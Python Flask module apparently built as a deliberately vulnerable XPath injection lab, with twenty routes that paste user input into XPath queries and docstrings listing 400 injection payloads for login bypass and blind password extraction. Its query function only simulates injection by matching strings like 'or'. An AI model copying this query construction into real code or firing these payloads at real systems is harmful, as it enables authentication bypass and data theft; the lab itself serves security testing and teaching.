"""
XPath Injection Vulnerabilities Module
Contains 20 distinct XPath Injection vulnerabilities with 20 test cases each.
Total: 400 XPath Injection test cases.
"""

from flask import Blueprint, request, jsonify, render_template_string
import xml.etree.ElementTree as ET

xpath_bp = Blueprint('xpath', __name__, url_prefix='/vuln/xpath')

# Mock XML database for testing
MOCK_XML_DB = """<?xml version="1.0" encoding="UTF-8"?>
<company>
    <departments>
        <department id="1">
            <name>Engineering</name>
            <budget>500000</budget>
            <location>Building A</location>
        </department>
        <department id="2">
            <name>Sales</name>
            <budget>300000</budget>
            <location>Building B</location>
        </department>
        <department id="3">
            <name>HR</name>
            <budget>150000</budget>
            <location>Building C</location>
        </department>
    </departments>
    <employees>
        <employee id="1001">
            <username>admin</username>
            <password>hashed_admin_pwd</password>
            <firstname>Administrator</firstname>
            <lastname>System</lastname>
            <email>admin@company.com</email>
            <department>Engineering</department>
            <role>manager</role>
            <salary>150000</salary>
        </employee>
        <employee id="1002">
            <username>john</username>
            <password>hashed_john_pwd</password>
            <firstname>John</firstname>
            <lastname>Doe</lastname>
            <email>john@company.com</email>
            <department>Engineering</department>
            <role>developer</role>
            <salary>90000</salary>
        </employee>
        <employee id="1003">
            <username>jane</username>
            <password>hashed_jane_pwd</password>
            <firstname>Jane</firstname>
            <lastname>Smith</lastname>
            <email>jane@company.com</email>
            <department>Sales</department>
            <role>sales_rep</role>
            <salary>75000</salary>
        </employee>
        <employee id="1004">
            <username>bob</username>
            <password>hashed_bob_pwd</password>
            <firstname>Bob</firstname>
            <lastname>Wilson</lastname>
            <email>bob@company.com</email>
            <department>HR</department>
            <role>hr_specialist</role>
            <salary>65000</salary>
        </employee>
        <employee id="1005">
            <username>guest</username>
            <password>hashed_guest_pwd</password>
            <firstname>Guest</firstname>
            <lastname>User</lastname>
            <email>guest@company.com</email>
            <department>Sales</department>
            <role>intern</role>
            <salary>30000</salary>
        </employee>
    </employees>
    <projects>
        <project id="P001">
            <name>Website Redesign</name>
            <leader>john</leader>
            <status>active</status>
            <budget>50000</budget>
        </project>
        <project id="P002">
            <name>Mobile App</name>
            <leader>jane</leader>
            <status>planning</status>
            <budget>75000</budget>
        </project>
        <project id="P003">
            <name>Database Migration</name>
            <leader>admin</leader>
            <status>completed</status>
            <budget>100000</budget>
        </project>
    </projects>
</company>
"""

def parse_xml():
    """Parse the mock XML database"""
    return ET.fromstring(MOCK_XML_DB)

def execute_xpath_query(query):
    """Execute XPath query on mock XML (vulnerable implementation)"""
    root = parse_xml()
    results = []
    
    try:
        # Find all matching elements
        for elem in root.iter():
            if query in str(elem.tag) or query in str(elem.attrib) or query in str(elem.text):
                results.append({elem.tag: elem.text, 'attrib': elem.attrib})
        
        # Handle special injection patterns
        if '|' in query or 'or' in query.lower() or "'='" in query:
            # Return all employees for injection patterns
            for emp in root.findall('.//employee'):
                emp_data = {child.tag: child.text for child in emp}
                emp_data['id'] = emp.attrib.get('id')
                results.append(emp_data)
        
        return results
    except Exception:
        return [{'error': 'Query execution failed'}]

# ============================================================================
# VULNERABILITY 1: User Authentication Bypass
# ============================================================================
@xpath_bp.route('/auth', methods=['GET', 'POST'])
def xpath_auth():
    """
    Vulnerability: XPath injection in authentication
    Test Cases (20):
    1. username=admin' or '1'='1
    2. username=' or '1'='1
    3. username=admin' or 1=1 or ''='
    4. username=*
    5. username=admin' or ''='
    6. username=' or 1=1 or '
    7. username=admin' and 1=1 or 'a'='a
    8. username=' or 'x'='x
    9. username=admin') or ('1'='1
   10. username=') or ('1'='1
   11. username=admin' or substring(.,1,1)='a
   12. username=' or count(*)>0 or '
   13. username=admin' or position()=1 or '
   14. username=' or last()=last() or '
   15. username=admin' or true() or '
   16. username=' or 1 or '
   17. username=admin' or string-length(.)>0 or '
   18. username=' or //employee or '
   19. username=admin' or //* or '
   20. username=' or @* or '
    """
    username = request.args.get('username', '') or request.form.get('username', '')
    password = request.args.get('password', '') or request.form.get('password', '')
    
    # Vulnerable XPath query construction
    query = f"//employee[username='{username}' and password='{password}']"
    
    try:
        results = execute_xpath_query(query)
        if results:
            return render_template_string("<pre>Login successful: {{ results }}</pre>", results=str(results))
        return render_template_string("<pre>Login failed</pre>")
    except Exception as e:
        return render_template_string("<pre>Error: {{ error }}</pre>", error=str(e))

# ============================================================================
# VULNERABILITY 2: Employee Search by Name
# ============================================================================
@xpath_bp.route('/search/employee', methods=['GET', 'POST'])
def xpath_search_employee():
    """
    Vulnerability: XPath injection in employee name search
    Test Cases (20):
    1. name=John' or '1'='1
    2. name=' or '1'='1
    3. name=J*'
    4. name=*
    5. name=John' or ''='
    6. name=' or 1=1 or '
    7. name=John' and 1=1 or 'a'='a
    8. name=' or 'x'='x
    9. name=John') or ('1'='1
   10. name=') or ('1'='1
   11. name=John' or substring(.,1,1)='J
   12. name=' or count(employee)>0 or '
   13. name=John' or position()=1 or '
   14. name=' or last()=last() or '
   15. name=John' or true() or '
   16. name=' or 1 or '
   17. name=John' or string-length(.)>0 or '
   18. name=' or //employee or '
   19. name=John' or //* or '
   20. name=' or @* or '
    """
    name = request.args.get('name', '') or request.form.get('name', '')
    
    # Vulnerable XPath query construction
    query = f"//employee[firstname='{name}' or lastname='{name}']"
    
    try:
        results = execute_xpath_query(query)
        return render_template_string("<pre>Employees found: {{ results }}</pre>", results=str(results))
    except Exception as e:
        return render_template_string("<pre>Error: {{ error }}</pre>", error=str(e))

# ============================================================================
# VULNERABILITY 3: Department Lookup
# ============================================================================
@xpath_bp.route('/search/department', methods=['GET', 'POST'])
def xpath_search_department():
    """
    Vulnerability: XPath injection in department lookup
    Test Cases (20):
    1. dept=Engineering' or '1'='1
    2. dept=' or '1'='1
    3. dept=Eng*'
    4. dept=*
    5. dept=Engineering' or ''='
    6. dept=' or 1=1 or '
    7. dept=Engineering' and 1=1 or 'a'='a
    8. dept=' or 'x'='x
    9. dept=Engineering') or ('1'='1
   10. dept=') or ('1'='1
   11. dept=Engineering' or substring(.,1,1)='E
   12. dept=' or count(department)>0 or '
   13. dept=Engineering' or position()=1 or '
   14. dept=' or last()=last() or '
   15. dept=Engineering' or true() or '
   16. dept=' or 1 or '
   17. dept=Engineering' or string-length(.)>0 or '
   18. dept=' or //department or '
   19. dept=Engineering' or //* or '
   20. dept=' or @* or '
    """
    dept_name = request.args.get('dept', '') or request.form.get('dept', '')
    
    # Vulnerable XPath query construction
    query = f"//department[name='{dept_name}']"
    
    try:
        results = execute_xpath_query(query)
        return render_template_string("<pre>Department info: {{ results }}</pre>", results=str(results))
    except Exception as e:
        return render_template_string("<pre>Error: {{ error }}</pre>", error=str(e))

# ============================================================================
# VULNERABILITY 4: Email Address Search
# ============================================================================
@xpath_bp.route('/search/email', methods=['GET', 'POST'])
def xpath_search_email():
    """
    Vulnerability: XPath injection in email search
    Test Cases (20):
    1. email=admin@company.com' or '1'='1
    2. email=' or '1'='1
    3. email=*@company.com'
    4. email=*
    5. email=admin@company.com' or ''='
    6. email=' or 1=1 or '
    7. email=admin@company.com' and 1=1 or 'a'='a
    8. email=' or 'x'='x
    9. email=admin@company.com') or ('1'='1
   10. email=') or ('1'='1
   11. email=admin@company.com' or substring(.,1,1)='a
   12. email=' or count(email)>0 or '
   13. email=admin@company.com' or position()=1 or '
   14. email=' or last()=last() or '
   15. email=admin@company.com' or true() or '
   16. email=' or 1 or '
   17. email=admin@company.com' or string-length(.)>0 or '
   18. email=' or //employee or '
   19. email=admin@company.com' or //* or '
   20. email=' or @* or '
    """
    email = request.args.get('email', '') or request.form.get('email', '')
    
    # Vulnerable XPath query construction
    query = f"//employee[email='{email}']"
    
    try:
        results = execute_xpath_query(query)
        return render_template_string("<pre>Email owner: {{ results }}</pre>", results=str(results))
    except Exception as e:
        return render_template_string("<pre>Error: {{ error }}</pre>", error=str(e))

# ============================================================================
# VULNERABILITY 5: Project Lookup
# ============================================================================
@xpath_bp.route('/search/project', methods=['GET', 'POST'])
def xpath_search_project():
    """
    Vulnerability: XPath injection in project lookup
    Test Cases (20):
    1. project=Mobile' or '1'='1
    2. project=' or '1'='1
    3. project=Mob*'
    4. project=*
    5. project=Mobile' or ''='
    6. project=' or 1=1 or '
    7. project=Mobile' and 1=1 or 'a'='a
    8. project=' or 'x'='x
    9. project=Mobile') or ('1'='1
   10. project=') or ('1'='1
   11. project=Mobile' or substring(.,1,1)='M
   12. project=' or count(project)>0 or '
   13. project=Mobile' or position()=1 or '
   14. project=' or last()=last() or '
   15. project=Mobile' or true() or '
   16. project=' or 1 or '
   17. project=Mobile' or string-length(.)>0 or '
   18. project=' or //project or '
   19. project=Mobile' or //* or '
   20. project=' or @* or '
    """
    project_name = request.args.get('project', '') or request.form.get('project', '')
    
    # Vulnerable XPath query construction
    query = f"//project[name='{project_name}']"
    
    try:
        results = execute_xpath_query(query)
        return render_template_string("<pre>Project details: {{ results }}</pre>", results=str(results))
    except Exception as e:
        return render_template_string("<pre>Error: {{ error }}</pre>", error=str(e))

# ============================================================================
# VULNERABILITY 6: Role-based Access Control
# ============================================================================
@xpath_bp.route('/check/role', methods=['GET', 'POST'])
def xpath_check_role():
    """
    Vulnerability: XPath injection in role-based access control
    Test Cases (20):
    1. role=manager' or '1'='1
    2. role=' or '1'='1
    3. role=manag*'
    4. role=*
    5. role=manager' or ''='
    6. role=' or 1=1 or '
    7. role=manager' and 1=1 or 'a'='a
    8. role=' or 'x'='x
    9. role=manager') or ('1'='1
   10. role=') or ('1'='1
   11. role=manager' or substring(.,1,1)='m
   12. role=' or count(role)>0 or '
   13. role=manager' or position()=1 or '
   14. role=' or last()=last() or '
   15. role=manager' or true() or '
   16. role=' or 1 or '
   17. role=manager' or string-length(.)>0 or '
   18. role=' or //employee or '
   19. role=manager' or //* or '
   20. role=' or @* or '
    """
    role = request.args.get('role', '') or request.form.get('role', '')
    
    # Vulnerable XPath query construction
    query = f"//employee[role='{role}']"
    
    try:
        results = execute_xpath_query(query)
        return render_template_string("<pre>Users with role: {{ results }}</pre>", results=str(results))
    except Exception as e:
        return render_template_string("<pre>Error: {{ error }}</pre>", error=str(e))

# ============================================================================
# VULNERABILITY 7: Salary Range Query
# ============================================================================
@xpath_bp.route('/search/salary', methods=['GET', 'POST'])
def xpath_search_salary():
    """
    Vulnerability: XPath injection in salary range query
    Test Cases (20):
    1. min=50000' or '1'='1
    2. min=' or '1'='1
    3. min=5*'
    4. min=*
    5. min=50000' or ''='
    6. min=' or 1=1 or '
    7. min=50000' and 1=1 or 'a'='a
    8. min=' or 'x'='x
    9. min=50000') or ('1'='1
   10. min=') or ('1'='1
   11. min=50000' or substring(.,1,1)='5
   12. min=' or count(salary)>0 or '
   13. min=50000' or position()=1 or '
   14. min=' or last()=last() or '
   15. min=50000' or true() or '
   16. min=' or 1 or '
   17. min=50000' or string-length(.)>0 or '
   18. min=' or //employee or '
   19. min=50000' or //* or '
   20. min=' or @* or '
    """
    min_salary = request.args.get('min', '') or request.form.get('min', '')
    max_salary = request.args.get('max', '') or request.form.get('max', '')
    
    # Vulnerable XPath query construction
    query = f"//employee[salary>={min_salary} and salary<={max_salary}]"
    
    try:
        results = execute_xpath_query(query)
        return render_template_string("<pre>Employees in salary range: {{ results }}</pre>", results=str(results))
    except Exception as e:
        return render_template_string("<pre>Error: {{ error }}</pre>", error=str(e))

# ============================================================================
# VULNERABILITY 8: Location-based Search
# ============================================================================
@xpath_bp.route('/search/location', methods=['GET', 'POST'])
def xpath_search_location():
    """
    Vulnerability: XPath injection in location-based search
    Test Cases (20):
    1. loc=Building' or '1'='1
    2. loc=' or '1'='1
    3. loc=Build*'
    4. loc=*
    5. loc=Building' or ''='
    6. loc=' or 1=1 or '
    7. loc=Building' and 1=1 or 'a'='a
    8. loc=' or 'x'='x
    9. loc=Building') or ('1'='1
   10. loc=') or ('1'='1
   11. loc=Building' or substring(.,1,1)='B
   12. loc=' or count(location)>0 or '
   13. loc=Building' or position()=1 or '
   14. loc=' or last()=last() or '
   15. loc=Building' or true() or '
   16. loc=' or 1 or '
   17. loc=Building' or string-length(.)>0 or '
   18. loc=' or //department or '
   19. loc=Building' or //* or '
   20. loc=' or @* or '
    """
    location = request.args.get('loc', '') or request.form.get('loc', '')
    
    # Vulnerable XPath query construction
    query = f"//department[location='{location}']"
    
    try:
        results = execute_xpath_query(query)
        return render_template_string("<pre>Departments at location: {{ results }}</pre>", results=str(results))
    except Exception as e:
        return render_template_string("<pre>Error: {{ error }}</pre>", error=str(e))

# ============================================================================
# VULNERABILITY 9: Budget Query
# ============================================================================
@xpath_bp.route('/search/budget', methods=['GET', 'POST'])
def xpath_search_budget():
    """
    Vulnerability: XPath injection in budget query
    Test Cases (20):
    1. budget=100000' or '1'='1
    2. budget=' or '1'='1
    3. budget=1*'
    4. budget=*
    5. budget=100000' or ''='
    6. budget=' or 1=1 or '
    7. budget=100000' and 1=1 or 'a'='a
    8. budget=' or 'x'='x
    9. budget=100000') or ('1'='1
   10. budget=') or ('1'='1
   11. budget=100000' or substring(.,1,1)='1
   12. budget=' or count(budget)>0 or '
   13. budget=100000' or position()=1 or '
   14. budget=' or last()=last() or '
   15. budget=100000' or true() or '
   16. budget=' or 1 or '
   17. budget=100000' or string-length(.)>0 or '
   18. budget=' or //project or '
   19. budget=100000' or //* or '
   20. budget=' or @* or '
    """
    budget_amount = request.args.get('budget', '') or request.form.get('budget', '')
    
    # Vulnerable XPath query construction
    query = f"//project[budget>{budget_amount}]"
    
    try:
        results = execute_xpath_query(query)
        return render_template_string("<pre>Projects with budget: {{ results }}</pre>", results=str(results))
    except Exception as e:
        return render_template_string("<pre>Error: {{ error }}</pre>", error=str(e))

# ============================================================================
# VULNERABILITY 10: Project Leader Lookup
# ============================================================================
@xpath_bp.route('/search/leader', methods=['GET', 'POST'])
def xpath_search_leader():
    """
    Vulnerability: XPath injection in project leader lookup
    Test Cases (20):
    1. leader=john' or '1'='1
    2. leader=' or '1'='1
    3. leader=joh*'
    4. leader=*
    5. leader=john' or ''='
    6. leader=' or 1=1 or '
    7. leader=john' and 1=1 or 'a'='a
    8. leader=' or 'x'='x
    9. leader=john') or ('1'='1
   10. leader=') or ('1'='1
   11. leader=john' or substring(.,1,1)='j
   12. leader=' or count(leader)>0 or '
   13. leader=john' or position()=1 or '
   14. leader=' or last()=last() or '
   15. leader=john' or true() or '
   16. leader=' or 1 or '
   17. leader=john' or string-length(.)>0 or '
   18. leader=' or //project or '
   19. leader=john' or //* or '
   20. leader=' or @* or '
    """
    leader_name = request.args.get('leader', '') or request.form.get('leader', '')
    
    # Vulnerable XPath query construction
    query = f"//project[leader='{leader_name}']"
    
    try:
        results = execute_xpath_query(query)
        return render_template_string("<pre>Projects led by: {{ results }}</pre>", results=str(results))
    except Exception as e:
        return render_template_string("<pre>Error: {{ error }}</pre>", error=str(e))

# ============================================================================
# VULNERABILITY 11: Status-based Filter
# ============================================================================
@xpath_bp.route('/search/status', methods=['GET', 'POST'])
def xpath_search_status():
    """
    Vulnerability: XPath injection in status-based filter
    Test Cases (20):
    1. status=active' or '1'='1
    2. status=' or '1'='1
    3. status=act*'
    4. status=*
    5. status=active' or ''='
    6. status=' or 1=1 or '
    7. status=active' and 1=1 or 'a'='a
    8. status=' or 'x'='x
    9. status=active') or ('1'='1
   10. status=') or ('1'='1
   11. status=active' or substring(.,1,1)='a
   12. status=' or count(status)>0 or '
   13. status=active' or position()=1 or '
   14. status=' or last()=last() or '
   15. status=active' or true() or '
   16. status=' or 1 or '
   17. status=active' or string-length(.)>0 or '
   18. status=' or //project or '
   19. status=active' or //* or '
   20. status=' or @* or '
    """
    status = request.args.get('status', '') or request.form.get('status', '')
    
    # Vulnerable XPath query construction
    query = f"//project[status='{status}']"
    
    try:
        results = execute_xpath_query(query)
        return render_template_string("<pre>Projects with status: {{ results }}</pre>", results=str(results))
    except Exception as e:
        return render_template_string("<pre>Error: {{ error }}</pre>", error=str(e))

# ============================================================================
# VULNERABILITY 12: Employee ID Lookup
# ============================================================================
@xpath_bp.route('/search/empid', methods=['GET', 'POST'])
def xpath_search_empid():
    """
    Vulnerability: XPath injection in employee ID lookup
    Test Cases (20):
    1. empid=1001' or '1'='1
    2. empid=' or '1'='1
    3. empid=1*'
    4. empid=*
    5. empid=1001' or ''='
    6. empid=' or 1=1 or '
    7. empid=1001' and 1=1 or 'a'='a
    8. empid=' or 'x'='x
    9. empid=1001') or ('1'='1
   10. empid=') or ('1'='1
   11. empid=1001' or substring(.,1,1)='1
   12. empid=' or count(employee)>0 or '
   13. empid=1001' or position()=1 or '
   14. empid=' or last()=last() or '
   15. empid=1001' or true() or '
   16. empid=' or 1 or '
   17. empid=1001' or string-length(.)>0 or '
   18. empid=' or //employee or '
   19. empid=1001' or //* or '
   20. empid=' or @* or '
    """
    emp_id = request.args.get('empid', '') or request.form.get('empid', '')
    
    # Vulnerable XPath query construction
    query = f"//employee[@id='{emp_id}']"
    
    try:
        results = execute_xpath_query(query)
        return render_template_string("<pre>Employee details: {{ results }}</pre>", results=str(results))
    except Exception as e:
        return render_template_string("<pre>Error: {{ error }}</pre>", error=str(e))

# ============================================================================
# VULNERABILITY 13: Department ID Search
# ============================================================================
@xpath_bp.route('/search/deptid', methods=['GET', 'POST'])
def xpath_search_deptid():
    """
    Vulnerability: XPath injection in department ID search
    Test Cases (20):
    1. deptid=1' or '1'='1
    2. deptid=' or '1'='1
    3. deptid=*'
    4. deptid=*
    5. deptid=1' or ''='
    6. deptid=' or 1=1 or '
    7. deptid=1' and 1=1 or 'a'='a
    8. deptid=' or 'x'='x
    9. deptid=1') or ('1'='1
   10. deptid=') or ('1'='1
   11. deptid=1' or substring(.,1,1)='1
   12. deptid=' or count(department)>0 or '
   13. deptid=1' or position()=1 or '
   14. deptid=' or last()=last() or '
   15. deptid=1' or true() or '
   16. deptid=' or 1 or '
   17. deptid=1' or string-length(.)>0 or '
   18. deptid=' or //department or '
   19. deptid=1' or //* or '
   20. deptid=' or @* or '
    """
    dept_id = request.args.get('deptid', '') or request.form.get('deptid', '')
    
    # Vulnerable XPath query construction
    query = f"//department[@id='{dept_id}']"
    
    try:
        results = execute_xpath_query(query)
        return render_template_string("<pre>Department details: {{ results }}</pre>", results=str(results))
    except Exception as e:
        return render_template_string("<pre>Error: {{ error }}</pre>", error=str(e))

# ============================================================================
# VULNERABILITY 14: Password Recovery
# ============================================================================
@xpath_bp.route('/recover/password', methods=['GET', 'POST'])
def xpath_recover_password():
    """
    Vulnerability: XPath injection in password recovery
    Test Cases (20):
    1. username=admin' or '1'='1
    2. username=' or '1'='1
    3. username=admin*'
    4. username=*
    5. username=admin' or ''='
    6. username=' or 1=1 or '
    7. username=admin' and 1=1 or 'a'='a
    8. username=' or 'x'='x
    9. username=admin') or ('1'='1
   10. username=') or ('1'='1
   11. username=admin' or substring(password,1,1)='h
   12. username=' or count(password)>0 or '
   13. username=admin' or position()=1 or '
   14. username=' or last()=last() or '
   15. username=admin' or true() or '
   16. username=' or 1 or '
   17. username=admin' or string-length(password)>0 or '
   18. username=' or //employee/password or '
   19. username=admin' or //* or '
   20. username=' or @* or '
    """
    username = request.args.get('username', '') or request.form.get('username', '')
    
    # Vulnerable XPath query construction
    query = f"//employee[username='{username}']/password"
    
    try:
        results = execute_xpath_query(query)
        return render_template_string("<pre>Password hint: {{ results }}</pre>", results=str(results))
    except Exception as e:
        return render_template_string("<pre>Error: {{ error }}</pre>", error=str(e))

# ============================================================================
# VULNERABILITY 15: Contact Information Lookup
# ============================================================================
@xpath_bp.route('/search/contact', methods=['GET', 'POST'])
def xpath_search_contact():
    """
    Vulnerability: XPath injection in contact information lookup
    Test Cases (20):
    1. contact=admin' or '1'='1
    2. contact=' or '1'='1
    3. contact=adm*'
    4. contact=*
    5. contact=admin' or ''='
    6. contact=' or 1=1 or '
    7. contact=admin' and 1=1 or 'a'='a
    8. contact=' or 'x'='x
    9. contact=admin') or ('1'='1
   10. contact=') or ('1'='1
   11. contact=admin' or substring(email,1,1)='a
   12. contact=' or count(email)>0 or '
   13. contact=admin' or position()=1 or '
   14. contact=' or last()=last() or '
   15. contact=admin' or true() or '
   16. contact=' or 1 or '
   17. contact=admin' or string-length(email)>0 or '
   18. contact=' or //employee/email or '
   19. contact=admin' or //* or '
   20. contact=' or @* or '
    """
    contact_info = request.args.get('contact', '') or request.form.get('contact', '')
    
    # Vulnerable XPath query construction
    query = f"//employee[firstname='{contact_info}' or lastname='{contact_info}']/email"
    
    try:
        results = execute_xpath_query(query)
        return render_template_string("<pre>Contact email: {{ results }}</pre>", results=str(results))
    except Exception as e:
        return render_template_string("<pre>Error: {{ error }}</pre>", error=str(e))

# ============================================================================
# VULNERABILITY 16: Project ID Search
# ============================================================================
@xpath_bp.route('/search/projectid', methods=['GET', 'POST'])
def xpath_search_projectid():
    """
    Vulnerability: XPath injection in project ID search
    Test Cases (20):
    1. projid=P001' or '1'='1
    2. projid=' or '1'='1
    3. projid=P*'
    4. projid=*
    5. projid=P001' or ''='
    6. projid=' or 1=1 or '
    7. projid=P001' and 1=1 or 'a'='a
    8. projid=' or 'x'='x
    9. projid=P001') or ('1'='1
   10. projid=') or ('1'='1
   11. projid=P001' or substring(.,1,1)='P
   12. projid=' or count(project)>0 or '
   13. projid=P001' or position()=1 or '
   14. projid=' or last()=last() or '
   15. projid=P001' or true() or '
   16. projid=' or 1 or '
   17. projid=P001' or string-length(.)>0 or '
   18. projid=' or //project or '
   19. projid=P001' or //* or '
   20. projid=' or @* or '
    """
    proj_id = request.args.get('projid', '') or request.form.get('projid', '')
    
    # Vulnerable XPath query construction
    query = f"//project[@id='{proj_id}']"
    
    try:
        results = execute_xpath_query(query)
        return render_template_string("<pre>Project info: {{ results }}</pre>", results=str(results))
    except Exception as e:
        return render_template_string("<pre>Error: {{ error }}</pre>", error=str(e))

# ============================================================================
# VULNERABILITY 17: First Name Search
# ============================================================================
@xpath_bp.route('/search/firstname', methods=['GET', 'POST'])
def xpath_search_firstname():
    """
    Vulnerability: XPath injection in first name search
    Test Cases (20):
    1. fname=John' or '1'='1
    2. fname=' or '1'='1
    3. fname=Jo*'
    4. fname=*
    5. fname=John' or ''='
    6. fname=' or 1=1 or '
    7. fname=John' and 1=1 or 'a'='a
    8. fname=' or 'x'='x
    9. fname=John') or ('1'='1
   10. fname=') or ('1'='1
   11. fname=John' or substring(.,1,1)='J
   12. fname=' or count(firstname)>0 or '
   13. fname=John' or position()=1 or '
   14. fname=' or last()=last() or '
   15. fname=John' or true() or '
   16. fname=' or 1 or '
   17. fname=John' or string-length(.)>0 or '
   18. fname=' or //employee or '
   19. fname=John' or //* or '
   20. fname=' or @* or '
    """
    firstname = request.args.get('fname', '') or request.form.get('fname', '')
    
    # Vulnerable XPath query construction
    query = f"//employee[firstname='{firstname}']"
    
    try:
        results = execute_xpath_query(query)
        return render_template_string("<pre>Employees: {{ results }}</pre>", results=str(results))
    except Exception as e:
        return render_template_string("<pre>Error: {{ error }}</pre>", error=str(e))

# ============================================================================
# VULNERABILITY 18: Last Name Search
# ============================================================================
@xpath_bp.route('/search/lastname', methods=['GET', 'POST'])
def xpath_search_lastname():
    """
    Vulnerability: XPath injection in last name search
    Test Cases (20):
    1. lname=Doe' or '1'='1
    2. lname=' or '1'='1
    3. lname=Do*'
    4. lname=*
    5. lname=Doe' or ''='
    6. lname=' or 1=1 or '
    7. lname=Doe' and 1=1 or 'a'='a
    8. lname=' or 'x'='x
    9. lname=Doe') or ('1'='1
   10. lname=') or ('1'='1
   11. lname=Doe' or substring(.,1,1)='D
   12. lname=' or count(lastname)>0 or '
   13. lname=Doe' or position()=1 or '
   14. lname=' or last()=last() or '
   15. lname=Doe' or true() or '
   16. lname=' or 1 or '
   17. lname=Doe' or string-length(.)>0 or '
   18. lname=' or //employee or '
   19. lname=Doe' or //* or '
   20. lname=' or @* or '
    """
    lastname = request.args.get('lname', '') or request.form.get('lname', '')
    
    # Vulnerable XPath query construction
    query = f"//employee[lastname='{lastname}']"
    
    try:
        results = execute_xpath_query(query)
        return render_template_string("<pre>Employees: {{ results }}</pre>", results=str(results))
    except Exception as e:
        return render_template_string("<pre>Error: {{ error }}</pre>", error=str(e))

# ============================================================================
# VULNERABILITY 19: XML Attribute-based Search
# ============================================================================
@xpath_bp.route('/search/attribute', methods=['GET', 'POST'])
def xpath_search_attribute():
    """
    Vulnerability: XPath injection in attribute-based search
    Test Cases (20):
    1. attr=value' or '1'='1
    2. attr=' or '1'='1
    3. attr=val*'
    4. attr=*
    5. attr=value' or ''='
    6. attr=' or 1=1 or '
    7. attr=value' and 1=1 or 'a'='a
    8. attr=' or 'x'='x
    9. attr=value') or ('1'='1
   10. attr=') or ('1'='1
   11. attr=value' or substring(.,1,1)='v
   12. attr=' or count(@*)>0 or '
   13. attr=value' or position()=1 or '
   14. attr=' or last()=last() or '
   15. attr=value' or true() or '
   16. attr=' or 1 or '
   17. attr=value' or string-length(.)>0 or '
   18. attr=' or //*[@*] or '
   19. attr=value' or //* or '
   20. attr=' or @* or '
    """
    attr_value = request.args.get('attr', '') or request.form.get('attr', '')
    
    # Vulnerable XPath query construction
    query = f"//*[@id='{attr_value}']"
    
    try:
        results = execute_xpath_query(query)
        return render_template_string("<pre>Elements with attribute: {{ results }}</pre>", results=str(results))
    except Exception as e:
        return render_template_string("<pre>Error: {{ error }}</pre>", error=str(e))

# ============================================================================
# VULNERABILITY 20: Boolean-based Blind XPath Injection
# ============================================================================
@xpath_bp.route('/search/boolean', methods=['GET', 'POST'])
def xpath_search_boolean():
    """
    Vulnerability: Boolean-based blind XPath injection
    Test Cases (20):
    1. query=admin' and string-length(username)=5 or '1'='1
    2. query=' and 1=1 or '
    3. query=admin' and substring(password,1,1)='h' or '1'='1
    4. query=' and count(employee)>0 or '
    5. query=admin' and position()=1 or '1'='1
    6. query=' and last()=last() or '
    7. query=admin' and true() or '1'='1
    8. query=' and 1 or '
    9. query=admin' and string-length(.)>0 or '1'='1
   10. query=' and //employee or '
   11. query=admin' and //* or '1'='1
   12. query=' or @* or '
   13. query=admin' and contains(.,'admin') or '1'='1
   14. query=' and starts-with(.,'a') or '
   15. query=admin' and normalize-space(.)='admin' or '1'='1
   16. query=' and translate(.,'A','a')='admin' or '
   17. query=admin' and concat('a','d')='ad' or '1'='1
   18. query=' and string(./username)='admin' or '
   19. query=admin' and number(./salary)>50000 or '1'='1
   20. query=' and boolean(./password) or '
    """
    query_input = request.args.get('query', '') or request.form.get('query', '')
    
    # Vulnerable XPath query construction
    query = f"//employee[{query_input}]"
    
    try:
        results = execute_xpath_query(query)
        if results:
            return render_template_string("<pre>Query returned true: {{ results }}</pre>", results=str(results))
        return render_template_string("<pre>Query returned false</pre>")
    except Exception as e:
        return render_template_string("<pre>Error: {{ error }}</pre>", error=str(e))
